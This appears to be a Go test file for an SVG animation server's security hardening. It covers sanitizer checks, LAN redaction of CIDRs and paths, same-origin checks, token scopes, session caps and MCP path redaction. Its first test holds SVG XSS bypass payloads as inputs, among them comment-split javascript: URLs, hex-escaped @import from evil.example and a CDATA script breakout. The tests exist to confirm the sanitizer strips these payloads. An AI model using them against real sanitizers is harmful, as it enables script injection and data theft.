package web

import (
	"bytes"
	"context"
	"database/sql"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"gitea.seaoffate.net/blackgrape/svg-animator/internal/db"
	appwf "gitea.seaoffate.net/blackgrape/svg-animator/internal/workflow"
	enginewf "gitea.seaoffate.net/blackgrape/svg-animator/pkg/engine/workflow"
)

func TestStage35_SEC01_SVGSanitizerHardening(t *testing.T) {
	cases := []struct {
		name      string
		input     string
		forbidden []string
	}{
		{
			name:      "html_integration_point_desc_meta_refresh",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><desc><meta http-equiv="refresh" content="0;url=https://evil.example"/></desc><rect width="10" height="10"/></svg>`,
			forbidden: []string{"<meta", "http-equiv", "evil.example"},
		},
		{
			name:      "html_integration_point_title_form_input",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><title><form action="https://evil.example"><input name="pw"/></form></title><circle r="5"/></svg>`,
			forbidden: []string{"<form", "<input", "evil.example"},
		},
		{
			name:      "css_backslash_hex_escape_import",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><style>@\69mport url("https://evil.example/x.css"); rect { fill: #22d3ee; }</style><rect width="10" height="10"/></svg>`,
			forbidden: []string{"@import", `@\69mport`},
		},
		{
			name:      "css_comment_split_import_and_javascript",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><style>@/**/import "https://evil.example/a.css"; .a { background: url(java/**/script:alert(1)); }</style></svg>`,
			forbidden: []string{"@import", "@/**/import", "javascript:"},
		},
		{
			name:      "inline_style_comment_split_javascript",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10" style="background:url(java/**/script:alert(1))"/></svg>`,
			forbidden: []string{"style=", "javascript:"},
		},
		{
			name:      "cdata_mixed_case_style_breakout",
			input:     `<svg xmlns="http://www.w3.org/2000/svg"><style><![CDATA[ rect { fill: red; } </StYlE><script>alert(1)</script> ]]></style></svg>`,
			forbidden: []string{"<script>", "</script>"},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			out := sanitizeSVGMarkup(tc.input)
			if strings.Contains(out, "</StYlE>") {
				t.Fatalf("expected case-variant </StYlE> breakout inside CDATA to be stripped, got:\n%s", out)
			}
			lower := strings.ToLower(out)
			if strings.Count(lower, "</style>") > 1 {
				t.Fatalf("expected at most 1 closing </style> tag, got:\n%s", out)
			}
			for _, bad := range tc.forbidden {
				if strings.Contains(lower, strings.ToLower(bad)) {
					t.Fatalf("expected sanitized SVG not to contain %q, got:\n%s", bad, out)
				}
			}
		})
	}
}

func TestStage35_SEC02_RedactionOfHostPathsAndCIDRsOnNonLoopback(t *testing.T) {
	tmpDir := t.TempDir()
	cfg := ServerConfig{
		Mode:       "server",
		BindAddr:   "0.0.0.0:18099",
		DataDir:    tmpDir,
		CacheDir:   filepath.Join(tmpDir, "cache"),
		ConfigPath: filepath.Join(tmpDir, "config.json"),
		Version:    "1.4.0-stage35",
		AccessPolicy: AccessPolicyConfig{
			Mode:         "cidr_allowlist",
			AllowedCIDRs: []string{"127.0.0.1/32", "192.168.100.0/24"},
		},
	}
	handler, wfState, err := NewAccessPolicyHandlerForTest(cfg, 600, time.Minute)
	if err != nil {
		t.Fatalf("NewAccessPolicyHandlerForTest: %v", err)
	}
	t.Cleanup(func() { wfState.shutdownAsyncRuns(context.Background()) })

	// 1. Non-loopback LAN request to /api/agent/v1/discovery must NOT leak allowedCidrs
	reqLAN := httptest.NewRequest(http.MethodGet, "http://192.168.100.40:8088/api/agent/v1/discovery", nil)
	reqLAN.RemoteAddr = "192.168.100.77:51234"
	recLAN := httptest.NewRecorder()
	handler.ServeHTTP(recLAN, reqLAN)
	if recLAN.Code != http.StatusOK {
		t.Fatalf("expected 200 on discovery, got %d: %s", recLAN.Code, recLAN.Body.String())
	}
	if strings.Contains(recLAN.Body.String(), "192.168.100.0/24") {
		t.Fatalf("non-loopback discovery leaked allowedCidrs: %s", recLAN.Body.String())
	}

	// 2. Direct loopback request to /api/agent/v1/discovery preserves allowedCidrs
	reqLoop := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:8088/api/agent/v1/discovery", nil)
	reqLoop.RemoteAddr = "127.0.0.1:51235"
	recLoop := httptest.NewRecorder()
	handler.ServeHTTP(recLoop, reqLoop)
	if recLoop.Code != http.StatusOK || !strings.Contains(recLoop.Body.String(), "192.168.100.0/24") {
		t.Fatalf("loopback discovery should include allowedCidrs: code=%d body=%s", recLoop.Code, recLoop.Body.String())
	}

	// 3. Non-loopback /api/system/health omits pid and /api/system/diagnostics blanks host binary paths
	reqHealthLAN := httptest.NewRequest(http.MethodGet, "http://192.168.100.40:8088/api/system/health", nil)
	reqHealthLAN.RemoteAddr = "192.168.100.77:51236"
	recHealthLAN := httptest.NewRecorder()
	handler.ServeHTTP(recHealthLAN, reqHealthLAN)
	if strings.Contains(recHealthLAN.Body.String(), `"pid"`) {
		t.Fatalf("non-loopback /api/system/health leaked pid: %s", recHealthLAN.Body.String())
	}

	reqDiagLAN := httptest.NewRequest(http.MethodGet, "http://192.168.100.40:8088/api/system/diagnostics", nil)
	reqDiagLAN.RemoteAddr = "192.168.100.77:51237"
	recDiagLAN := httptest.NewRecorder()
	handler.ServeHTTP(recDiagLAN, reqDiagLAN)
	var diagPayload struct {
		Browser struct {
			Path string `json:"path"`
		} `json:"browser"`
		FFmpeg struct {
			Path string `json:"path"`
		} `json:"ffmpeg"`
	}
	if err := json.Unmarshal(recDiagLAN.Body.Bytes(), &diagPayload); err != nil {
		t.Fatalf("unmarshal diagnostics: %v", err)
	}
	if diagPayload.Browser.Path != "" || diagPayload.FFmpeg.Path != "" {
		t.Fatalf("expected non-loopback diagnostics paths redacted, got browser=%q ffmpeg=%q", diagPayload.Browser.Path, diagPayload.FFmpeg.Path)
	}
}

func TestStage35_SEC03_SameOriginAndProxyHostHardening(t *testing.T) {
	// 1. Direct (unproxied) request with Origin matching AllowedExternalOrigins but mismatched Host must fail checkSameOrigin
	reqDirect := httptest.NewRequest(http.MethodPost, "http://192.168.100.40:8088/api/projects/save", strings.NewReader(`{}`))
	reqDirect.Host = "192.168.100.40:8088"
	reqDirect.Header.Set("Origin", "https://echo4svg.seaoffate.net")
	ctxDirect := context.WithValue(reqDirect.Context(), proxyContextKey{}, RequestProxyContext{
		PeerIP:                 netip.MustParseAddr("192.168.100.77"),
		PeerIPValid:            true,
		ClientIP:               netip.MustParseAddr("192.168.100.77"),
		ClientIPValid:          true,
		FromTrustedProxy:       false,
		EffectiveScheme:        "http",
		EffectiveHost:          "192.168.100.40:8088",
		AllowedExternalOrigins: map[string]bool{"https://echo4svg.seaoffate.net": true},
	})
	if checkSameOrigin(reqDirect.WithContext(ctxDirect)) {
		t.Fatal("expected !FromTrustedProxy request with cross-host AllowedExternalOrigins Origin to be rejected")
	}

	// 2. Sec-Fetch-Site: cross-site or same-site must always be rejected even when Origin is absent
	reqSecFetch := httptest.NewRequest(http.MethodPost, "http://127.0.0.1:8088/api/projects/save", strings.NewReader(`{}`))
	reqSecFetch.Host = "127.0.0.1:8088"
	reqSecFetch.Header.Set("Sec-Fetch-Site", "same-site")
	if checkSameOrigin(reqSecFetch) {
		t.Fatal("expected Sec-Fetch-Site: same-site to be rejected by checkSameOrigin")
	}
}

func TestStage35_SEC04_ExportSVAScopeAndMethodChecks(t *testing.T) {
	tmpDir := t.TempDir()
	if err := db.InitDB(filepath.Join(tmpDir, "studio_library.db")); err != nil {
		t.Fatalf("InitDB: %v", err)
	}
	t.Cleanup(func() { _ = db.CloseDB() })

	cfg := ServerConfig{
		Mode:       "server",
		BindAddr:   "0.0.0.0:18099",
		DataDir:    tmpDir,
		CacheDir:   filepath.Join(tmpDir, "cache"),
		ConfigPath: filepath.Join(tmpDir, "config.json"),
		AccessPolicy: AccessPolicyConfig{
			Mode: "authenticated",
		},
	}
	handler, wfState, err := NewAccessPolicyHandlerForTest(cfg, 600, time.Minute)
	if err != nil {
		t.Fatalf("NewAccessPolicyHandlerForTest: %v", err)
	}
	t.Cleanup(func() {
		wfState.shutdownAsyncRuns(context.Background())
	})

	// Discover-only token must NOT be allowed to hit /api/projects/export-sva (requires ScopeArtifact)
	rawDiscover, _, err := wfState.tokens.CreateToken("discover-only", []enginewf.PermissionScope{enginewf.ScopeDiscover})
	if err != nil {
		t.Fatalf("CreateToken: %v", err)
	}
	reqExport := httptest.NewRequest(http.MethodGet, "http://192.168.100.40:8088/api/projects/export-sva?id=test", nil)
	reqExport.RemoteAddr = "198.51.100.25:44000"
	reqExport.Header.Set("Authorization", "Bearer "+rawDiscover)
	recExport := httptest.NewRecorder()
	handler.ServeHTTP(recExport, reqExport)
	if recExport.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for discover-only token on /api/projects/export-sva, got %d: %s", recExport.Code, recExport.Body.String())
	}

	// POST to /api/export/progress and /api/export/bundle must return 405 Method Not Allowed
	rawArt, _, err := wfState.tokens.CreateToken("artifact-tok", []enginewf.PermissionScope{enginewf.ScopeArtifact})
	if err != nil {
		t.Fatalf("CreateToken artifact: %v", err)
	}
	for _, ep := range []string{"/api/export/progress", "/api/export/bundle"} {
		req := httptest.NewRequest(http.MethodPost, "http://192.168.100.40:8088"+ep, nil)
		req.RemoteAddr = "198.51.100.25:44001"
		req.Header.Set("Authorization", "Bearer "+rawArt)
		rec := httptest.NewRecorder()
		handler.ServeHTTP(rec, req)
		if rec.Code != http.StatusMethodNotAllowed {
			t.Fatalf("expected 405 for POST %s, got %d", ep, rec.Code)
		}
	}

	// public_unauthenticated mode must still block non-loopback unauthenticated POST /api/ai/config unless AllowLanAIConfig
	pubCfg := cfg
	pubCfg.AccessPolicy = AccessPolicyConfig{
		Mode:             "public_unauthenticated",
		AllowLanAIConfig: false,
	}
	pubHandler, pubWF, err := NewAccessPolicyHandlerForTest(pubCfg, 600, time.Minute)
	if err != nil {
		t.Fatalf("NewAccessPolicyHandlerForTest pub: %v", err)
	}
	t.Cleanup(func() { pubWF.shutdownAsyncRuns(context.Background()) })

	reqAI := httptest.NewRequest(http.MethodPost, "http://192.168.100.40:8088/api/ai/config", strings.NewReader(`{"enabled":false}`))
	reqAI.RemoteAddr = "192.168.100.77:51000"
	reqAI.Host = "192.168.100.40:8088"
	reqAI.Header.Set("Origin", "http://192.168.100.40:8088")
	recAI := httptest.NewRecorder()
	pubHandler.ServeHTTP(recAI, reqAI)
	if recAI.Code != http.StatusForbidden && recAI.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401/403 on remote unauthenticated POST /api/ai/config in public_unauthenticated mode, got %d: %s", recAI.Code, recAI.Body.String())
	}
}

func TestStage35_SEC05_PerUserStudioSessionCapIsolation(t *testing.T) {
	tmpDir := t.TempDir()
	cfg := ServerConfig{
		Mode:       "server",
		DataDir:    tmpDir,
		ConfigPath: filepath.Join(tmpDir, "config.json"),
	}
	policy, err := ValidateAccessPolicy(AccessPolicyConfig{Mode: "authenticated"})
	if err != nil {
		t.Fatalf("ValidateAccessPolicy: %v", err)
	}
	trust, err := compileProxyTrust(policy)
	if err != nil {
		t.Fatalf("compileProxyTrust: %v", err)
	}
	mgr := newStudioSessionManager(cfg, policy, trust)
	if _, err := mgr.users.CreateUser("alice", "StrongPass#Alice123", "admin"); err != nil {
		t.Fatalf("CreateUser alice: %v", err)
	}
	if _, err := mgr.users.CreateUser("bob", "StrongPass#Bob4567", "editor"); err != nil {
		t.Fatalf("CreateUser bob: %v", err)
	}

	aliceSess, err := mgr.createSession("alice", "admin")
	if err != nil {
		t.Fatalf("createSession alice: %v", err)
	}
	// Bob creates 25 sessions (exceeding per-user cap of 16); Alice's session must NOT be evicted!
	for i := 0; i < 25; i++ {
		if _, err := mgr.createSession("bob", "editor"); err != nil {
			t.Fatalf("createSession bob %d: %v", i, err)
		}
	}

	mgr.mu.Lock()
	_, aliceAlive := mgr.sessions[aliceSess.ID]
	bobCount := 0
	for _, s := range mgr.sessions {
		if strings.EqualFold(s.Username, "bob") {
			bobCount++
		}
	}
	mgr.mu.Unlock()

	if !aliceAlive {
		t.Fatal("Alice's session was evicted by Bob's session churn (SEC-05 regression)")
	}
	if bobCount > 16 {
		t.Fatalf("expected Bob's sessions capped at 16, got %d", bobCount)
	}
}

func TestStage35_SEC06_OutputStorageProtectedDirsAndInitialQuota(t *testing.T) {
	tmpDir := t.TempDir()
	dataDir := filepath.Join(tmpDir, "data")
	cfgDir := filepath.Join(tmpDir, "etc")
	safeExportDir := filepath.Join(tmpDir, "exports")
	tempArtifactDir := filepath.Join(tmpDir, "temp_artifacts")
	for _, d := range []string{dataDir, cfgDir, safeExportDir, tempArtifactDir} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatalf("MkdirAll %s: %v", d, err)
		}
	}
	// Seed a non-tmp regular file inside tempArtifactDir to confirm initialUsedBytes accounts for it
	if err := os.WriteFile(filepath.Join(tempArtifactDir, "retained.dat"), bytes.Repeat([]byte("A"), 512), 0o600); err != nil {
		t.Fatalf("WriteFile retained.dat: %v", err)
	}

	mgr := NewOutputStorageManager(OutputStorageConfig{
		TempDir:      tempArtifactDir,
		TempMaxBytes: 1024,
		NamedDestinations: map[string]string{
			"bad_data":      dataDir,
			"bad_parent":    tmpDir,
			"bad_workflows": filepath.Join(dataDir, "workflows", "proj1"),
			"bad_cfg":       cfgDir,
			"safe_out":      safeExportDir,
		},
	}, filepath.Join(tmpDir, "cache"))
	mgr.RestrictProtectedDirectories(dataDir, cfgDir)

	st := mgr.Status()
	tempInfo, _ := st["tempStorage"].(map[string]any)
	usedBytes, _ := tempInfo["usedBytes"].(int64)
	if usedBytes < 512 {
		t.Fatalf("expected initial tempStorage.usedBytes >= 512 from retained regular file, got %d", usedBytes)
	}
	dests, _ := st["namedDestinations"].([]string)
	for _, key := range dests {
		if key == "bad_data" || key == "bad_parent" || key == "bad_workflows" || key == "bad_cfg" {
			t.Fatalf("protected named destination %q was not pruned: %v", key, dests)
		}
	}
	if _, _, _, err := mgr.WriteNamedDestination("safe_out", "studio_library.db", []byte("nope")); err == nil {
		t.Fatal("expected WriteNamedDestination to reject protected .db filename")
	}
	if _, _, _, err := mgr.WriteNamedDestination("safe_out", "config.json", []byte("{}")); err == nil {
		t.Fatal("expected WriteNamedDestination to reject protected config.json filename")
	}
}

func TestStage35_WF03_WF04_DB02_MCPAndMigrations(t *testing.T) {
	tmpDir := t.TempDir()
	libDBPath := filepath.Join(tmpDir, "studio_library.db")
	if err := db.InitDB(libDBPath); err != nil {
		t.Fatalf("InitDB: %v", err)
	}
	t.Cleanup(func() { _ = db.CloseDB() })

	// DB-02: Verify PRAGMA user_version >= 1 on studio_library.db and workflow.db
	rawLib, err := sql.Open("sqlite", libDBPath)
	if err != nil {
		t.Fatalf("sql.Open lib: %v", err)
	}
	defer rawLib.Close()
	var uvLib int
	if err := rawLib.QueryRow("PRAGMA user_version").Scan(&uvLib); err != nil || uvLib < 1 {
		t.Fatalf("expected studio_library.db PRAGMA user_version >= 1, got %d (err=%v)", uvLib, err)
	}

	wsRoot := filepath.Join(tmpDir, "workflows")
	wfDBPath := filepath.Join(wsRoot, "proj-s35", "workflow.db")
	if err := os.MkdirAll(filepath.Dir(wfDBPath), 0o755); err != nil {
		t.Fatalf("MkdirAll wfDBPath: %v", err)
	}
	store, err := appwf.OpenStore(wfDBPath)
	if err != nil {
		t.Fatalf("OpenStore: %v", err)
	}
	defer store.Close()

	rawWF, err := sql.Open("sqlite", wfDBPath)
	if err != nil {
		t.Fatalf("sql.Open wf: %v", err)
	}
	defer rawWF.Close()
	var uvWF int
	if err := rawWF.QueryRow("PRAGMA user_version").Scan(&uvWF); err != nil || uvWF < 1 {
		t.Fatalf("expected workflow.db PRAGMA user_version >= 1, got %d (err=%v)", uvWF, err)
	}

	// DB-02: Component historical GetComponent returns exact requested Version and HeadVersion
	if _, err := db.SaveComponent(db.ComponentRecord{
		ComponentSummary: db.ComponentSummary{
			ComponentID:   "comp.badge",
			Name:          "Badge",
			LatestVersion: "1.0.0",
		},
		DefinitionJSON: `{"v":1}`,
		Changelog:      "initial",
	}); err != nil {
		t.Fatalf("SaveComponent v1: %v", err)
	}
	if _, err := db.SaveComponent(db.ComponentRecord{
		ComponentSummary: db.ComponentSummary{
			ComponentID:   "comp.badge",
			Name:          "Badge",
			LatestVersion: "1.1.0",
		},
		DefinitionJSON: `{"v":2}`,
		Changelog:      "second",
	}); err != nil {
		t.Fatalf("SaveComponent v2: %v", err)
	}
	v1Rec, err := db.GetComponent("comp.badge", "1.0.0")
	if err != nil {
		t.Fatalf("GetComponent 1.0.0: %v", err)
	}
	if v1Rec.Version != "1.0.0" || v1Rec.LatestVersion != "1.0.0" || v1Rec.HeadVersion != "1.1.0" {
		t.Fatalf("unexpected historical component version fields: Version=%q LatestVersion=%q HeadVersion=%q", v1Rec.Version, v1Rec.LatestVersion, v1Rec.HeadVersion)
	}

	// WF-04: ApplyAtomicScriptBatch removes stale master.json when saving master.yaml
	projDir := filepath.Join(wsRoot, "proj-batch")
	ws, err := appwf.InitWorkspace(projDir)
	if err != nil {
		t.Fatalf("InitWorkspace: %v", err)
	}
	defer ws.Close()
	staleJSON := filepath.Join(projDir, "master.json")
	if err := os.WriteFile(staleJSON, []byte(`{"stale":true}`), 0o644); err != nil {
		t.Fatalf("WriteFile staleJSON: %v", err)
	}
	yamlMaster := "schemaVersion: \"1.0.0\"\nproject:\n  id: \"proj-batch\"\n  name: \"Batch\"\n  version: \"1.0.0\"\nsubprojects:\n  - id: \"core\"\n    name: \"Core\"\n    stages:\n      - id: \"s1\"\n        name: \"Stage 1\"\n        tasks:\n          - id: \"t1\"\n            skill: \"canvas.configure\"\n            params:\n              width: 320\n              height: 180\n"
	if _, err := appwf.ApplyAtomicScriptBatch(ws, appwf.BatchScriptUpdateRequest{MasterScript: &yamlMaster}); err != nil {
		t.Fatalf("ApplyAtomicScriptBatch: %v", err)
	}
	if _, err := os.Stat(staleJSON); !os.IsNotExist(err) {
		t.Fatalf("expected stale master.json to be removed after master.yaml batch update, stat err=%v", err)
	}

	// WF-03: Remote HTTP MCP server redacts host filesystem paths
	mcpSrv := &appwf.MCPServer{
		WorkspaceRoot:   wsRoot,
		EngineVersion:   "1.4.0-stage35",
		RedactHostPaths: true,
	}
	var outBuf bytes.Buffer
	initLine := `{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"workflow_init_project","arguments":{"projectId":"mcp-proj","masterScript":` + mustJSONString(t, strings.ReplaceAll(yamlMaster, "proj-batch", "mcp-proj")) + `}}}` + "\n"
	if err := mcpSrv.ServeStdio(context.Background(), strings.NewReader(initLine), &outBuf); err != nil {
		t.Fatalf("MCPServer.ServeStdio: %v", err)
	}
	if strings.Contains(outBuf.String(), tmpDir) || strings.Contains(outBuf.String(), `"error"`) {
		t.Fatalf("expected RedactHostPaths MCP output to succeed without leaking host tmpDir %q, got: %s", tmpDir, outBuf.String())
	}
}

func mustJSONString(t *testing.T, s string) string {
	t.Helper()
	b, err := json.Marshal(s)
	if err != nil {
		t.Fatalf("json.Marshal: %v", err)
	}
	return string(b)
}
